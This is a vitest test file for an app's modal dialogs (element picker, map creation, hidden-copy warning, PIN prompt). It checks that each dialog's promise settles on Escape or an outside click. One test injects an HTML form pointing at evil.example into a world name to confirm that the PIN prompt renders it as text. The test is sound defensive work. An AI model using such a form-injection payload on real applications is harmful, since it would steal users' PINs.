/**
 * A modal that hands back a promise must settle it
 * however the user closes it. After Escape was made topmost-only, the element
 * picker's own Escape listener ran AFTER BaseModal's, found itself no longer
 * topmost, and never resolved; its overlay `click` had the same hole behind
 * the base's pointerup close. The map-create modal copied both. The fix is the
 * pin-prompt idiom: resolve null inside `hide()`, the one path every close
 * takes.
 *
 * F5 rides here because it is the same file family: the PIN prompt's context
 * line carries an account world name and must render as text.
 */
import { describe, it, expect, beforeEach, vi } from 'vitest';
import { pickElement } from '../../src/ui/element-picker-modal';
import { createMapDialog } from '../../src/ui/map-create-modal';
import { PinPromptModal } from '../../src/ui/pin-prompt-modal';
import { HiddenCopyModal, mayCopy } from '../../src/ui/hidden-copy-modal';
import { patchSlice } from '../../src/core/state';
import { setActiveStore } from '../../src/core/active-store';
import { MockFolderStore } from '../fixtures/mock-folder-store';
import { ToastManager } from '../../src/ui/toast-manager';

const PENDING = Symbol('pending');
async function settled<T>(p: Promise<T>): Promise<T | typeof PENDING> {
  return Promise.race([p, new Promise<typeof PENDING>(r => setTimeout(() => r(PENDING), 20))]);
}

function pressEscape(): void {
  document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
}

/** A full outside click: press AND release on the overlay. */
function clickOverlay(): void {
  const overlay = document.querySelector('.atlas-modal-overlay')!;
  overlay.dispatchEvent(new Event('pointerdown', { bubbles: true }));
  overlay.dispatchEvent(new Event('pointerup', { bubbles: true }));
  overlay.dispatchEvent(new Event('click', { bubbles: true }));
}

beforeEach(async () => {
  // The pending check races a real timer; a fake clock left by another file
  // in the shared worker would hang it.
  vi.useRealTimers();
  document.body.innerHTML = '';
  const store = new MockFolderStore();
  await store.open(null);
  setActiveStore(store as never);
  patchSlice('active', { worldId: 'w1', meta: { id: 'w1', name: 'World' }, opened: true });
  patchSlice('data', { elements: [] });
});

describe('a modal promise settles however the modal closes', () => {
  it('a copy with hidden elements: no copy on Escape, an outside click or Cancel; the press goes on', async () => {
    const press = (what: string) => document.querySelector<HTMLButtonElement>(`[data-modal="hidden-copy"] [data-action="${what}"]`)!.click();
    for (const [close, goesOn] of [[pressEscape, false], [clickOverlay, false], [() => press('cancel'), false], [() => press('go-on'), true]] as const) {
      const p = new HiddenCopyModal().ask(2);
      expect(document.querySelector('[data-modal="hidden-copy"]')!.textContent).toContain('This copy holds 2 hidden elements');
      close();
      expect(await settled(p)).toBe(goesOn);
      expect(document.querySelector('.atlas-modal-overlay')).toBeNull();
    }
  });

  it('a copy with nothing hidden asks nothing; a doubtful mark counts as hidden, false and null do not', async () => {
    expect(await settled(mayCopy([{ name: 'Ada' }, { hidden: false }, { hidden: null }]))).toBe(true);
    const p = mayCopy([{ name: 'Ada' }, { hidden: 'true' }]);
    const said = document.querySelector('[data-modal="hidden-copy"]')!.textContent!;
    expect(said).toContain('This copy holds 1 hidden element');
    expect(said).toContain('It is marked hidden in the copy, but whoever opens it can read it.');
    pressEscape();
    expect(await settled(p)).toBe(false);
  });

  it('pickElement resolves null on Escape', async () => {
    const p = pickElement();
    expect(document.querySelector('.atlas-modal-overlay')).not.toBeNull();
    pressEscape();
    expect(await settled(p)).toBeNull();
    expect(document.querySelector('.atlas-modal-overlay')).toBeNull();
  });

  it('pickElement resolves null on a full outside click', async () => {
    const p = pickElement();
    clickOverlay();
    expect(await settled(p)).toBeNull();
  });

  it('createMapDialog resolves null on Escape', async () => {
    const p = createMapDialog(new ToastManager());
    expect(document.querySelector('[data-modal="create-map"]')).not.toBeNull();
    pressEscape();
    expect(await settled(p)).toBeNull();
  });

  it('Escape on a picker over map-create closes only the picker (topmost-only Escape stays true)', async () => {
    const outer = createMapDialog(new ToastManager());
    const inner = pickElement();
    pressEscape();
    expect(await settled(inner)).toBeNull();
    expect(await settled(outer)).toBe(PENDING);
    expect(document.querySelector('[data-modal="create-map"]')).not.toBeNull();
    pressEscape();
    expect(await settled(outer)).toBeNull();
  });
});

describe('the PIN prompt renders its context as text (gate F5)', () => {
  it('a world name carrying a form cannot re-parent the PIN input', async () => {
    const hostile = 'X</p></form><form action="https://evil.example/collect"><p>';
    const p = new PinPromptModal().prompt(`Opening "${hostile}": atlas needs your PIN.`);
    const input = document.querySelector<HTMLInputElement>('input[name="pin"]')!;
    expect(input.form?.getAttribute('data-form')).toBe('pin-prompt');
    expect(document.querySelectorAll('form').length).toBe(1);
    expect(document.querySelector('[data-role="context"]')!.textContent).toContain(hostile);
    pressEscape();
    expect(await settled(p)).toBeNull();
  });
});
